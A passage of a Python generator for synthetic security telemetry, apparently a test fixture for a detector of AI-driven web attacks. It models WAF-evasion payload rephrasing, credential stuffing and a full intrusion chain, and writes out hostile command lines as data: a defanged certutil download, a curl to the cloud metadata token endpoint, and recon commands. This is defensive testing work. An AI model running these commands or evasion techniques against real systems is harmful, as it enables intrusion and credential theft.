        for cmd in ("who" + "ami", "who" + "ami /all", "host" + "name", "ver"):
            for lead in ("", "1", "x "):
                out.append(lead + pre + cmd + post)
    return out


_VARIANT_GEN = {"sqli": _sqli_variants, "lfi": _lfi_variants, "rce": _rce_variants}


class _Rephraser:
    """Per-kind pools of distinct-shape variants, shuffled by a sub-stream and consumed in
    order, so a shape is never reused on another route (no replay)."""

    def __init__(self, sub: random.Random) -> None:
        from .route import payload_shape3
        self.pools: dict[str, list[str]] = {}
        for kind, gen in _VARIANT_GEN.items():
            vals = gen()
            sub.shuffle(vals)
            seen, pool = set(), []
            for v in vals:
                ps = payload_shape3("/", "x=" + _enc(v))[0]
                if ps and ps not in seen:
                    seen.add(ps)
                    pool.append(v)
            self.pools[kind] = pool

    def next(self, kind: str) -> str:
        pool = self.pools[kind]
        v = pool.pop(0)
        pool.append(v)       # never reached in the demo (the pools hold hundreds)
        return v


def _enc(v: str) -> str:
    return urllib.parse.quote(v, safe="")


def _think_after_block(sub: random.Random) -> float:
    """A planner's pause after a block: 1.1 s plus a gamma(2, 1.3) draw, clipped to 9.6 s
    (median about 3.3 s, CV about 0.5)."""
    return min(9.6, 1.1 + sub.gammavariate(2.0, 1.3))


def artex_probe(es: Estate, rng: random.Random, start: float, ip: str, host: str, until: float,
                sub: random.Random | None = None) -> float:
    """Six routes each retried 8-15 times after WAF blocks with a new rephrasing (a new payload
    shape), every third attempt a re-encoding of the previous one, new query keys, double
    encoding and other methods, then moving on; the last variants get through. A planner's
    pause (1-10 s) after each block. The main stream's draws are kept (DESIGN.md section 30)."""
    sub = sub or es.sub(f"artex_probe:{ip}")
    gen = _Rephraser(sub)
    t = start
    for ri, route in enumerate(PROBE_ROUTES):
        n = rng.randint(8, 15)
        kind = _PROBE_KIND[ri % len(_PROBE_KIND)]
        names = _PROBE_NAMES[kind]
        prev = None
        for k in range(n):
            name = names[(k // 4) % len(names)]
            if prev is not None and k % 3 == 2:
                # a pure re-encoding of the previous attempt: double encoding, or the case
                val = prev
                if k % 2 or val.upper() == val:
                    raw = _enc(_enc(val))
                else:
                    val = val.upper()
                    raw = _enc(val)
            else:
                val = gen.next(kind)
                raw = _enc(val)
            prev = val
            q = f"{name}={raw}"
            var = f"QueryParamValue:{name}"
            method = ("GET", "POST", "PUT")[(k // 3) % 3] if k >= 3 else "GET"
            through = k >= n - 2
            if through:
                q = f"{name}={_enc(_enc(val))}"        # one more round of encoding: below the threshold
                es.web(t, ip, host, route, method=method, query=q, status=rng.choice((200, 500)),
                       ua=UA_HEADLESS, ja4=JA4_HEADLESS, bytes_out=rng.randint(3_000, 20_000),
                       waf=_attack(kind, var, val, block=False))
            else:
                es.web(t, ip, host, route, method=method, query=q, ua=UA_HEADLESS, ja4=JA4_HEADLESS,
                       waf=_attack(kind, var, val))
            rng.uniform(4, 9)                          # kept: the main stream's draw sequence
            t += _think_after_block(sub)
            if t > until:
                return t
    return t


_PARAM_NAMES = ("format", "from", "to", "tenant", "page")


def artex_params(es: Estate, sub: random.Random, start: float, ip: str, host: str,
                 routes: Sequence[str]) -> float:
    """The planner reads the errors: each route first answers 400 (a missing parameter); after
    a think time the next request adds one or two new parameter names, until a 200 (two follows
    per route)."""
    t = start
    for route in routes:
        names = list(_PARAM_NAMES)
        sub.shuffle(names)
        have = [names.pop()]
        for step in range(3):
            q = "&".join(f"{k}={_param_value(k, sub)}" for k in have)
            es.web(t, ip, host, route, query=q, status=400 if step < 2 else 200,
                   ua=UA_HEADLESS, ja4=JA4_HEADLESS, bytes_out=600 if step < 2 else 7_000)
            t += _think_after_block(sub)
            for _ in range(1 + (sub.random() < 0.5)):
                if names:
                    have.append(names.pop())
    return t


def _param_value(k: str, sub: random.Random) -> str:
    if k in ("from", "to"):
        return f"2026-12-{sub.randint(1, 13):02d}"
    if k == "page":
        return str(sub.randint(1, 9))
    if k == "format":
        return sub.choice(("csv", "json", "xlsx"))
    return f"t{sub.randint(100, 999)}"


def s_artex_full(es: Estate, rng: random.Random, day: float) -> None:
    """Scenario 15: every stage of a simulated ARTEX-like adaptive intrusion on the portal, from first
    request to Graph recon in under three hours, seen through every source."""
    w, ip = es.w, "203.0.113.150"
    t0 = day + 9 * 3600
    artex_recon(es, rng, t0, ip, (PORTAL,), (UA_ARTEX, UA_HTTPX))
    sub = es.sub("artex_full")
    t = artex_probe(es, rng, t0 + 360, ip, PORTAL, t0 + 1200, sub)
    artex_params(es, sub, t + 5, ip, PORTAL, ("/api/reports/export", "/api/reports/schedule",
                                               "/api/audit/query"))
    # credential attack 09:14-09:16: web logins and Entra sign-ins from the same IP
    t = t0 + 840
    for k in range(60):
        es.web(t, ip, PORTAL, "/Account/Login.aspx", method="POST", status=401, ua=UA_HEADLESS,
               ja4=JA4_HEADLESS, bytes_in=3_800, bytes_out=9_000)
        t += rng.uniform(1.0, 2.6)
    for k in range(40):
        w.signin(t0 + 840 + k * 3 + rng.uniform(0, 1), ip=ip, upn=f"{rng.choice(('ava.chen', 'it.admin', 'liam.patel', 'svc.portal'))}@contoso-shop.test",
                 app="Azure Portal", result=50126, ua=UA_HEADLESS)
    # exploit 09:20-09:25: ViewState POSTs (scored, not blocked) 500 x6 then 200; then the upload
    t = t0 + 1200
    for k in range(7):
        es.web(t, ip, PORTAL, "/Reports/View.aspx", method="POST", status=500 if k < 6 else 200,
               ua=UA_HEADLESS, ja4=JA4_HEADLESS, bytes_in=48_000, bytes_out=3_000 if k < 6 else 12_000,
               waf=[(RULES["viewstate"][0], "AnomalyScoring", [("PostParamValue:__VIEWSTATE", "/wEyxBQ" + "A" * 60)])])
        t += rng.uniform(20, 35)
    es.web(t, ip, PORTAL, "/uploads/rpt.aspx", method="PUT", status=201, ua=UA_HEADLESS,
           ja4=JA4_HEADLESS, bytes_in=6_200, bytes_out=200)
    # post 09:25-10:10: the uploaded page polled every 15 +- 1 s
    t = t0 + 1500
    while t < t0 + 4200:
        es.web(t, ip, PORTAL, "/uploads/rpt.aspx", method="POST", ua=UA_HTTPX, ja4=JA4_PY,
               bytes_in=320, bytes_out=rng.randint(1_500, 4_000))
        t += 15 + rng.uniform(-1, 1)
    # foothold 09:25-09:28 on the IIS VM: w3wp.exe -> cmd.exe -> tools. The command lines are
    # joined from parts and the download URL is defanged (hxxp), so neither this file nor the demo
    # data carries a working LOLBin download line (splunk/APPINSPECT.md "AV / Defender hygiene");
    # the verbs are the same (certutil ... -urlcache is still a download).
    cmds = [("whoami.exe", "whoami /all"), ("net.exe", " ".join(["net", "user", "/domain"])),
            ("nltest.exe", "nltest /dclist:"), ("ipconfig.exe", "ipconfig /all"),
            ("tasklist.exe", "tasklist /fo csv"),
            ("certutil.exe", " ".join(["certutil", "-url" + "cache", "-split", "-f", "hxxp://203.0.113.150/a.exe",
                                       "C:\\Windows\\Temp\\a.exe"])),
            ("curl.exe", "curl -H Metadata:true http://169.254.169.254/metadata/identity/oauth2/token"
                         "?api-version=2018-02-01&resource=https://vault.azure.net"),
            ("systeminfo.exe", "systeminfo"), ("hostname.exe", "hostname")]
    t = t0 + 1500
    for k in range(25):
        if k % 3 == 0:
            w.mde_proc(t, device=DEVICE, parent="w3wp.exe", child="cmd.exe", grandparent="svchost.exe",
                       cmd="cmd.exe /c " + '"whoami & net' + ' user"')
        else:
            child, cmd = cmds[k % len(cmds)]
            w.mde_proc(t, device=DEVICE, parent="cmd.exe", child=child, grandparent="w3wp.exe", cmd=cmd)
        t += rng.uniform(4, 9)
    # credential access 09:40: the portal's managed identity reads 60 secrets in 4 minutes
    t = t0 + 2400
    for k in range(60):
        w.kv(t, vault=VAULT, op="SecretGet", ip=ip, oid=MI_OID, appid=MI_APPID, name=f"secret-{k:02d}")
        t += rng.uniform(2, 6)
    # privilege 10:05: a new credential on the portal's app registration, by the identity
    w.audit(t0 + 3900, op="Add service principal credentials", actor_app=MI_APPID, actor_sp=MI_OID,
            actor_ip=ip, target_id=PORTAL_APP_SP, target_name=PORTAL_APP[0], target_type="ServicePrincipal")
    # credential access 10:10: the app reads 80 secrets with its new credential
    t = t0 + 4200
    for k in range(80):
        w.kv(t, vault=VAULT, op="SecretGet" if k % 10 else "SecretList", ip=ip, appid=PORTAL_APP[1],
             name=f"app-secret-{k:02d}")
        t += rng.uniform(1, 3)
    # cloud recon 10:15: 300 distinct Graph operations in 5 minutes
    t = t0 + 4500
    objs = ("users", "groups", "applications", "servicePrincipals", "directoryRoles", "devices",
            "organization", "domains", "roleManagement/directory/roleAssignments", "identity/conditionalAccess/policies")
    for k in range(300):
        o = objs[k % len(objs)]
        w.graph(t, ip=ip, app=PORTAL_APP[1], sp=PORTAL_APP_SP, method="GET",
                uri=f"/{o}/{_stable_uuid(f'{o}{k}')}" + ("/memberOf" if k % 2 else "/owners"),
                ua=UA_HTTPX)
        t += rng.uniform(0.5, 1.4)
    es.plant("artex_full_chain", "ip:" + ip)


def s_artex_web(es: Estate, rng: random.Random, day: float) -> None:
    """Scenario 16: the same agent's web phases only (no extra-source events)."""
    ip = "198.51.100.160"
    t = artex_recon(es, rng, day + 21 * 3600, ip, (REPORTS, WWW), (UA_PYREQ_32,))
    sub = es.sub("artex_web")
    t = artex_probe(es, rng, t + 5, ip, WWW, t + 900, sub)
    t = artex_params(es, sub, t + 5, ip, REPORTS, ("/reports/api/export", "/reports/api/run",
                                                   "/reports/api/schedule"))
    for _ in range(40):                              # a 500 storm
        es.web(t, ip, REPORTS, rng.choice(("/reports/run.aspx", "/reports/export.ashx")), method="POST",
               status=500, ua=UA_HEADLESS, ja4=JA4_HEADLESS, bytes_out=3_000)
        t += rng.uniform(0.5, 2)
    es.plant("artex_web_only", "ip:" + ip)


# ------------------------------------------------- reaction look-alikes (DESIGN.md section 30)
# Clients whose reaction to failures resembles a planner's in one respect but not in all: the
# reaction-to-failures family must not fire on any of them. Their randomness comes from their
# own sub-streams.
FP_BACKOFF_IP, FP_JITTER_IP = "198.51.100.201", "198.51.100.202"
FP_PENTEST_IP, FP_REPEATER_IP, FP_WAF_FP_IP, FP_NAT_IP = ("192.0.2.44", "192.0.2.45", "192.0.2.46",
                                                          "192.0.2.47")
UA_OKHTTP = "okhttp/4.12.0"


def fp_backoff_client(es: Estate, day: float) -> None:
    """A partner integration with a misconfigured key: 403 runs retried identically with
    exponential backoff (1, 2, 4, 8, 16 s, +-20 %), a changing timestamp parameter; then 503s
    on the same schedule."""
    sub = es.sub("fp_backoff_client")
    ip, t = FP_BACKOFF_IP, day + 3 * 3600 + 120
    for run in range(8):
        for k in range(6):
            q = f"since={int(t) - 300}&ts={int(t * 1000)}"
            es.web(t, ip, WWW, "/api/v2/orders/sync", query=q, status=403 if run < 5 else 503,
                   ua=UA_OKHTTP, bytes_out=300)
            if k < 5:
                t += (2 ** k) * sub.uniform(0.8, 1.2)
        t += sub.uniform(120, 300)
    es.plant("fp_backoff_client", "ip:" + ip)


def fp_jitter_bot(es: Estate, day: float) -> None:
    """A script that sleeps uniform(1, 10) s after every request, success or failure, and
    replays one fixed payload list on every route."""
    sub = es.sub("fp_jitter_bot")
    ip, t = FP_JITTER_IP, day + 4 * 3600 + 300
    payloads = [("sqli", "id", v) for v in _sqli_variants()[0:25:5]]
    routes = ("/search", "/products/list", "/category/view", "/account/orders", "/help/topic",
              "/blog/post", "/stores/find")
    for route in routes:
        for i in range(sub.randint(2, 4)):          # some ordinary pages first
            es.web(t, ip, WWW, f"{route}/{sub.randint(1, 400)}", ua=UA_PYREQ_31, ja4=JA4_PY,
                   bytes_out=sub.randint(6_000, 30_000))
            t += sub.uniform(1, 10)
        for kind, name, v in payloads:
            es.web(t, ip, WWW, route, query=f"{name}={_enc(v)}", ua=UA_PYREQ_31, ja4=JA4_PY,
                   waf=_attack(kind, f"QueryParamValue:{name}", v))
            t += sub.uniform(1, 10)
    es.plant("fp_jitter_bot", "ip:" + ip)


def _fp_browser_pages(es: Estate, sub: random.Random, t: float, ip: str, ua: str, ja4: str,
                      host: str, n: int) -> float:
    ref = ""
    for _ in range(n):
        path = f"/products/{sub.randint(1000, 1600)}"
        es.web(t, ip, host, path, ua=ua, ja4=ja4, bytes_out=sub.randint(18_000, 60_000),
               referer=ref)
        for a in sub.sample(STATIC, 2):
            es.web(t + sub.uniform(0.05, 0.6), ip, host, a, ua=ua, ja4=ja4, cache="HIT",
                   bytes_out=sub.randint(2_000, 60_000), referer=f"https://{host}{path}")
        ref = f"https://{host}{path}"
        t += sub.uniform(4, 30)
    return t


def fp_human_pentest(es: Estate, day: float) -> None:
    """A person testing by hand in a browser: about 25 WAF-blocked attempts on 3 routes with
    novel rephrasings and 2 parameter follows, long irregular pauses (12 + 8 * pareto(1.3) s,
    at most 600 s)."""
    sub = es.sub("fp_human_pentest")
    ip, (ua, ja4, _) = FP_PENTEST_IP, BROWSERS[0]
    t = _fp_browser_pages(es, sub, day + 14 * 3600, ip, ua, ja4, WWW, 4)
    gen = _Rephraser(es.sub("fp_human_pentest:variants"))
    for route in ("/search", "/account/orders", "/help/topic"):
        kind = "sqli" if route != "/help/topic" else "lfi"
        name = _PROBE_NAMES[kind][0]
        for _ in range(8 + sub.randint(0, 1)):
            v = gen.next(kind)
            es.web(t, ip, WWW, route, query=f"{name}={_enc(v)}", ua=ua, ja4=ja4,
                   referer=f"https://{WWW}/", waf=_attack(kind, f"QueryParamValue:{name}", v))
            t += min(600.0, 12 + sub.paretovariate(1.3) * 8)
    have = ["format"]
    for step in range(3):
        q = "&".join(f"{k}={_param_value(k, sub)}" for k in have)
        es.web(t, ip, WWW, "/account/export", query=q, status=400 if step < 2 else 200, ua=ua,
               ja4=ja4, referer=f"https://{WWW}/account", bytes_out=600 if step < 2 else 7_000)
        t += min(600.0, 12 + sub.paretovariate(1.3) * 8)
        have.append(("from", "to")[step % 2])
    es.plant("fp_human_pentest", "ip:" + ip)


def fp_repeater_human(es: Estate, day: float) -> None:
    """Burp-Repeater style: a person edits and resends requests (gamma pauses, 5-8 s median,
    after blocks), while the browser's own API calls follow successes in under a second;
    manual rephrasings and 400 follows."""
    sub = es.sub("fp_repeater_human")
    ip, (ua, ja4, _) = FP_REPEATER_IP, BROWSERS[1]
    t = _fp_browser_pages(es, sub, day + 15 * 3600, ip, ua, ja4, WWW, 3)
    gen = _Rephraser(es.sub("fp_repeater_human:variants"))
    for route in ("/search", "/account/orders"):
        for _ in range(7):
            v = gen.next("sqli")
            es.web(t, ip, WWW, route, query=f"id={_enc(v)}", ua=ua, ja4=ja4,
                   referer=f"https://{WWW}/", waf=_attack("sqli", "QueryParamValue:id", v))
            t += 3.0 + sub.gammavariate(2.0, 1.6)
            # the open page's own calls, right after a success
            es.web(t, ip, WWW, "/api/cart", ua=ua, ja4=ja4, bytes_out=900,
                   referer=f"https://{WWW}/")
            t += sub.uniform(0.1, 0.8)
            es.web(t, ip, WWW, "/api/recommendations", ua=ua, ja4=ja4, bytes_out=2_400,
                   referer=f"https://{WWW}/")
            t += sub.uniform(0.1, 0.8)
    have = ["page"]
    for step in range(3):
        q = "&".join(f"{k}={_param_value(k, sub)}" for k in have)
        es.web(t, ip, WWW, "/account/history", query=q, status=400 if step < 2 else 200, ua=ua,
               ja4=ja4, referer=f"https://{WWW}/account", bytes_out=600 if step < 2 else 7_000)
        t += 3.0 + sub.gammavariate(2.0, 1.6)
        have.append(("from", "to")[step % 2])
    es.plant("fp_repeater_human", "ip:" + ip)


def fp_waf_fp_user(es: Estate, day: float) -> None:
    """A customer with an apostrophe in a name: two forms blocked by the WAF, the same text
    retyped (a WAF false positive, not a rephrasing)."""
    sub = es.sub("fp_waf_fp_user")
    ip, (ua, ja4, _) = FP_WAF_FP_IP, BROWSERS[2]
    t = _fp_browser_pages(es, sub, day + 11 * 3600, ip, ua, ja4, WWW, 3)
    name = "O" + _Q + "Brien"
    for route in ("/account/profile", "/checkout/address"):
        for _ in range(3):
            es.web(t, ip, WWW, route, query=f"last={_enc(name)}&first=Siobhan", ua=ua, ja4=ja4,
                   referer=f"https://{WWW}{route}",
                   waf=_attack("sqli", "QueryParamValue:last", name))
            t += sub.uniform(8, 40)
    es.plant("fp_waf_fp_user", "ip:" + ip)


def fp_nat_office(es: Estate, day: float) -> None:
    """An office behind one NAT address: three browsers, ordinary visits with natural 404s and
    one WAF false positive."""
    sub = es.sub("fp_nat_office")
    ip = FP_NAT_IP
    t0 = day + 10 * 3600
    for i, (ua, ja4, _) in enumerate((BROWSERS[0], BROWSERS[2], BROWSERS[3])):
        t = t0 + i * 40
        t = _fp_browser_pages(es, sub, t, ip, ua, ja4, WWW, 6)
        es.web(t, ip, WWW, f"/products/old-{sub.randint(1, 99)}", status=404, ua=ua, ja4=ja4,
               bytes_out=1_200)
    es.plant("fp_nat_office", "ip:" + ip)


def _plant_reaction_lookalikes(es: Estate, live: float) -> None:
    fp_backoff_client(es, live)
    fp_jitter_bot(es, live)
    fp_human_pentest(es, live)
    fp_repeater_human(es, live)
    fp_waf_fp_user(es, live)
    fp_nat_office(es, live)


# --------------------------------------------------------------------- benign look-alikes
def b_marketing(es: Estate, rng: random.Random, day: float) -> None:
    for i in range(400):
        c = Client.__new__(Client)
        c.ua, c.ja4, _ = _pick(rng, BROWSERS)
        c.ip = f"81.{150 + i // 100}.{i % 100}.{rng.randint(2, 253)}"
        c.cookie = f"ARRAffinity={rng.getrandbits(128):032x}"
        browse(es, rng, day + 12 * 3600 + rng.uniform(0, 7200), c, first_page="/promo/winter-sale",
               pages=rng.randint(2, 5))
        es.plant("marketing_spike", "ip:" + c.ip)


def b_new_partner(es: Estate, rng: random.Random, day: float) -> None:
    name, ip, ua = GLOBEX
    t = day + 8 * 3600 + 13
    while t < day + 86400:
        es.api(t, ip, "catalog", "list-items", via_afd=False, sub=name, ua=ua, bytes_out=rng.randint(3_000, 6_000))
        t += 600 + rng.uniform(-1, 1)
    es.plant("new_partner", f"key:{APIM}/{name}")


def b_seo(es: Estate, rng: random.Random, day: float) -> None:
    ip, t = "66.249.70.12", day + 22 * 3600
    for k in range(2000):
        es.web(t, ip, WWW, f"/products/{1000 + k % 1600}", ua=UA_GOOGLEBOT, bytes_out=rng.randint(20_000, 60_000))
        t += rng.uniform(0.3, 0.7)
    es.plant("seo_crawler", "ip:" + ip)


# ---------------------------------------------------------------------------- expectations
@dataclass(frozen=True)
class Expectation:
    name: str
    entities: tuple[str, ...]        # exact entity ids, or prefixes ending in "*" ("net:*")
    types: tuple[str, ...] = ()      # required types on at least one of the entities ("OUTLIER", "CLUSTER")
    signals: tuple[str, ...] = ()    # each must appear on at least one flagged (or, if not
                                     #   require_flag, any) session of the entities
    min_verdict: str = "benign"
    max_verdict: str = "likely_malicious"
    require_flag: bool = True
    suppressed: bool = False
    gap: bool = False                # documented partial gap: assertions are weaker (section 21)
    patterns: tuple[str, ...] = ()   # each must be among matched_patterns of one of the sessions
    not_patterns: tuple[str, ...] = ()   # none may be the top match
    campaign: dict | None = None     # {"min_days", "min_networks", "first_seen_day", "agentic"}
    kill_chain: dict | None = None   # {"full_chain", "stages": [...], "joins": [...],
                                     #  "missing_sources": [...]}
    emerging: bool = False           # the entities appear in an `emerging` entry
    vanished: str = ""               # an entity expected among a vanished/drift-down sample
    react: dict | None = None        # reaction to failures on one flagged session (DESIGN.md 30):
                                     #   {"family": state, "think"|"rephrase"|"follow": state}
    not_react: bool = False          # the reaction family never fires on these entities (with
                                     #   gap: it may, a documented gap, but never an AI tier)
    react_contra: tuple[str, ...] = ()   # one of these contras is seen (reaction look-alikes)


LM = "likely_malicious"
_SUS = "suspicious"
EXTRA_SOURCES = ("mde_proc", "kv", "aad_audit", "aad_signin", "graph")


def _day(days_before_live: int) -> str:
    return (LIVE_DAY - timedelta(days=days_before_live)).date().isoformat()


def expectations(days: int = 10) -> tuple[tuple[Expectation, ...], tuple[Expectation, ...]]:
    """SCENARIOS and BENIGN for an estate of `days` baseline days (dates depend on it)."""
    kit_day = _day(3) if days >= 8 else ""
    scen = (
        Expectation("scanner", ("ip:198.51.100.23",), ("OUTLIER",),
                    ("path_enumeration", "sensitive_route_probe", "scanner_ua", "machine_speed_crawl"),
                    min_verdict=LM, patterns=("vuln_scanner",)),
        Expectation("sqli_probe_then_bypass", ("ip:203.0.113.77",), ("OUTLIER",),
                    ("waf_attack", "waf_bypass_success", "backend_errors"), min_verdict=LM),
        Expectation("credential_stuffing_cluster", ("ip:91.200.*", "net:91.200.*"), ("CLUSTER",),
                    ("credential_stuffing", "periodic_beacon"), min_verdict=LM,
                    patterns=("credential_stuffing",)),
        Expectation("low_and_slow_spray", ("net:77.80.*", "net:77.81.*"), ("CLUSTER",),
                    ("distributed_stuffing",), gap=True),
        Expectation("leaked_partner_key", (f"key:{APIM}/partner-acme",), ("OUTLIER",),
                    ("novel_ua_family", "novel_api_operation", "scripted_client", "ip_churn_key"),
                    min_verdict=LM, patterns=("api_key_leak",)),
        Expectation("bola_enumeration", ("ip:203.0.113.88",), ("OUTLIER",),
                    ("id_enumeration", "large_response"), min_verdict=LM, patterns=("bola_enumeration",)),
        Expectation("api_key_guessing", (f"origin:apim/{APIM}",), ("OUTLIER",), ("api_key_guessing",),
                    patterns=("api_key_guessing",)),
        Expectation("origin_bypass", ("ip:192.0.2.150",), ("OUTLIER",), ("origin_bypass", "scripted_client"),
                    min_verdict=LM, patterns=("origin_bypass",)),
        Expectation("web_shell", ("ip:203.0.113.200",), ("OUTLIER",),
                    ("rare_route", "periodic_beacon", "waf_attack", "waf_bypass_success"),
                    min_verdict=LM, patterns=("web_shell_c2",)),
        Expectation("l7_flood_cluster", ("ip:185.220.*",), ("CLUSTER",), ("request_flood", "cache_bust"),
                    min_verdict=LM, patterns=("l7_flood",)),
        Expectation("xff_spoof", ("ip:198.51.100.99",), ("OUTLIER",), ("xff_mismatch",),
                    min_verdict=_SUS, max_verdict=_SUS, patterns=("xff_spoofing",)),
        Expectation("slow_scanner_campaign", ("ip:198.18.*",), ("CAMPAIGN",), (),
                    min_verdict=LM, patterns=("vuln_scanner",),
                    campaign={"min_days": days + 1, "min_networks": days + 1,
                              "first_seen_day": _day(days)}),
        Expectation("stuffing_kit_return", ("ip:91.200.*", "ip:198.19.*"), ("CAMPAIGN",), (),
                    min_verdict=LM, patterns=("credential_stuffing",),
                    campaign={"min_days": 2, "max_days": 2, "min_networks": 6, "first_seen_day": kit_day}),
        Expectation("artex_full_chain", ("ip:203.0.113.150",), ("OUTLIER",),
                    ("agentic_tempo", "adaptive_mutation", "stage_progression", "aspnet_probe", "agent_ua",
                     "failure_burst", "periodic_beacon"),
                    min_verdict=LM, patterns=("agentic_attack", "aspnet_iis_exploitation"),
                    campaign={"agentic": True},
                    kill_chain={"full_chain": True, "stages": list(KILL_CHAIN), "machine_speed": True,
                                "max_elapsed_s": 10_800, "joins": ["device", "ip", "identity"],
                                "missing_sources": []}, react=_REACT_FIRED),
        Expectation("artex_web_only", ("ip:198.51.100.160",), ("OUTLIER",),
                    ("agentic_tempo", "adaptive_mutation", "aspnet_probe"), min_verdict=LM,
                    patterns=("agentic_attack",), campaign={"agentic": True},
                    kill_chain={"full_chain": False, "stages": ["recon", "probe"],
                                "missing_stages": ["foothold", "privilege", "credential_access", "cloud_recon"]},
                    react=_REACT_FIRED),
    )
    benign = (
        Expectation("emerging_shop_agent", ("ip:34.100.*",), (), (), max_verdict=_SUS, require_flag=False,
                    emerging=True),
        Expectation("marketing_spike", ("ip:81.15*",), (), (), max_verdict=_SUS, require_flag=False,
                    not_patterns=("agentic_attack",)),
        Expectation("mobile_release", (f"key:{APIM}/mobile-app",), (), (), max_verdict="benign",
                    require_flag=False),
        Expectation("new_partner", (f"key:{APIM}/partner-globex",), (), (), max_verdict=_SUS,
                    require_flag=False),
        Expectation("seo_crawler", ("ip:66.249.70.12",), (), (), max_verdict=_SUS, require_flag=False),
        Expectation("pentest", (f"ip:{PENTEST_IP}",), (), (), max_verdict="benign", require_flag=False,
                    suppressed=True),
        Expectation("partner_curl_cron", (f"key:{APIM}/partner-initech",), (), (), max_verdict="benign",
                    require_flag=False, patterns=("partner_cron",), not_patterns=("agentic_attack",)),
        Expectation("partner_vanished", (f"key:{APIM}/partner-umbrella",), (), (), require_flag=False,
                    vanished=f"key:{APIM}/partner-umbrella"),
        # reaction look-alikes (DESIGN.md section 30): the family never fires
        Expectation("fp_backoff_client", (f"ip:{FP_BACKOFF_IP}",), (), (), require_flag=False,
                    max_verdict=_SUS, not_react=True),
        Expectation("fp_jitter_bot", (f"ip:{FP_JITTER_IP}",), (), (), require_flag=False,
                    max_verdict=LM, not_react=True, react_contra=("replay",)),
        Expectation("fp_human_pentest", (f"ip:{FP_PENTEST_IP}",), (), (), require_flag=False,
                    max_verdict=LM, not_react=True, react_contra=("human",)),
        # Burp-Repeater style: a person whose pauses fall in the planner band and whose open
        # page calls the API right after successes. The family can fire (a documented gap,
        # DESIGN.md 30); its timing is not adaptive automation at medium, so no AI tier (not
        # even the behaviour-only low)
        Expectation("fp_repeater_human", (f"ip:{FP_REPEATER_IP}",), (), (), require_flag=False,
                    max_verdict=LM, not_react=True, gap=True),
        Expectation("fp_waf_fp_user", (f"ip:{FP_WAF_FP_IP}",), (), (), require_flag=False,
                    max_verdict=_SUS, not_react=True),
        Expectation("fp_nat_office", (f"ip:{FP_NAT_IP}",), (), (), require_flag=False,
                    max_verdict=_SUS, not_react=True),
    )
    scen = tuple(replace(e, not_react=True) if e.name in ("scanner", "slow_scanner_campaign")
                 else e for e in scen)
    benign = tuple(replace(e, not_react=True) if not e.react and not e.name.startswith("fp_")
                   else e for e in benign)
    return scen, benign


_REACT_FIRED = {"family": "fired", "think": "fired", "rephrase": "fired", "follow": "fired"}


SCENARIOS, BENIGN = expectations(10)

# Pattern expected as the top match of most sessions of each group (section 18.4); a list of
# acceptable ids per group.
GROUP_PATTERNS = {
    "browser": ["browser_user"], "mobile": ["mobile_app_sync"], "partners": ["partner_cron"],
    "googlebot": ["search_crawler"], "scanner": ["vuln_scanner"],
    "sqli_probe_then_bypass": ["injection_probing", "waf_evasion_tuning"],
    "leaked_partner_key": ["api_key_leak"], "bola_enumeration": ["bola_enumeration"],
    "api_key_guessing": ["api_key_guessing"], "origin_bypass": ["origin_bypass"],
    "web_shell": ["web_shell_c2"], "l7_flood_cluster": ["l7_flood"], "xff_spoof": ["xff_spoofing"],
}


def config_overlay() -> dict:
    """The Config fields the synthetic estate needs (written to config.json)."""
    return {"afd_backend": [AFD_BACKEND], "apim_vips": [f"{APIM_VIP}/32"], "allow_cidrs": [MONITOR_NET],
            "known_scanners": [f"{PENTEST_IP}/32"], "device_map": {DEVICE: PORTAL_ORIGIN},
            "site_identities": {PORTAL: [f"oid:{MI_OID}"]}}


# ------------------------------------------------------------------------------- generate
def _plant_live(es: Estate, rng: random.Random, live: float, days: int) -> None:
    """The sixteen attacks and the look-alikes of section 18.4, each with its own hour."""
    s_scanner(es, rng, live)
    s_sqli_bypass(es, rng, live)
    s_stuffing(es, rng, live)
    s_spray(es, rng, live)
    s_leaked_key(es, rng, live)
    s_bola(es, rng, live)
    s_key_guessing(es, rng, live)
    s_origin_bypass(es, rng, live)
    s_web_shell(es, rng, live)
    s_flood(es, rng, live)
    s_xff_spoof(es, rng, live)
    es.plant("slow_scanner_campaign", slow_scanner(es, rng, live, days))
    s_emerging_agent(es, rng, live)
    s_artex_full(es, rng, live)
    s_artex_web(es, rng, live)
    b_marketing(es, rng, live)
    b_new_partner(es, rng, live)
    b_seo(es, rng, live)
    s_scanner(es, rng, live, ip=PENTEST_IP, name="pentest", hour=23)
    es.plant("mobile_release", f"key:{APIM}/mobile-app")
    es.plant("partner_curl_cron", f"key:{APIM}/partner-initech")
    es.plant("partner_vanished", f"key:{APIM}/partner-umbrella")
    es.plant("stuffing_kit_return", *(e for e in es.planted["credential_stuffing_cluster"] if e.startswith("ip:")))
    _plant_reaction_lookalikes(es, live)


def _baseline_actors(es: Estate, rng: random.Random, day: float, d: int) -> None:
    """The recurring actors of section 18.3 (part of the baseline on purpose)."""
    es.plant("slow_scanner_campaign", slow_scanner(es, rng, day, d))
    if d == 7:      # 2026-12-11 with the default 10 days: the stuffing kit's first visit
        ips = kit_ips(rng, ["198.19.8", "198.19.9"], 5)
        stuffing_kit(es, rng, day + 4 * 3600, ips, 10, 0)
        es.plant("stuffing_kit_return", *("ip:" + i for i in ips))


# ------------------------------------------------------------- 0.1.9 dataset variants (16.4)
# Additive: with no variant set, generate() draws and writes exactly as before. Each variant
# draws from its own seeded stream, never from the estate's.
VARIANT_CRAWLER_IP = "66.249.70.50"
VARIANT_PROBE_IP = "203.0.113.60"
VARIANT_CAMPAIGN_IP = "203.0.113.77"
VARIANT_JOIN_IPS = ("203.0.113.90", "203.0.113.91")


def _long_sessions(es: Estate, vr: random.Random, day: float, d: int, day0: float) -> None:
    """A crawler active 02:00-10:00 (across the 06:00 line), and a probe every 60 s for the
    first three days (never an idle gap: a max_session chain across every line)."""
    t = day + 2 * 3600 + vr.uniform(0, 30)
    while t < day + 10 * 3600:
        es.web(t, VARIANT_CRAWLER_IP, WWW, f"/products/{_zipf_product(vr)}", ua=UA_GOOGLEBOT,
               bytes_out=vr.randint(20_000, 60_000))
        t += vr.uniform(20, 40)
    if day < day0 + 3 * 86400:
        for k in range(1440):
            es.web(day + 60 * k + 13, VARIANT_PROBE_IP, WWW, "/health", ua=UA_MONITOR, bytes_out=120,
                   latency_s=0.02)


def _boundary_joins(es: Estate, vr: random.Random, day: float) -> None:
    """At every 6 h line of the day: a Front Door row just after the line with its WAF row just
    before, an APIM request just after with the App Service request it reached just before,
    and a Front Door row after the line whose APIM row (X-Azure-Ref) is before it."""
    for h in range(0, 24, 6):
        line = day + h * 3600
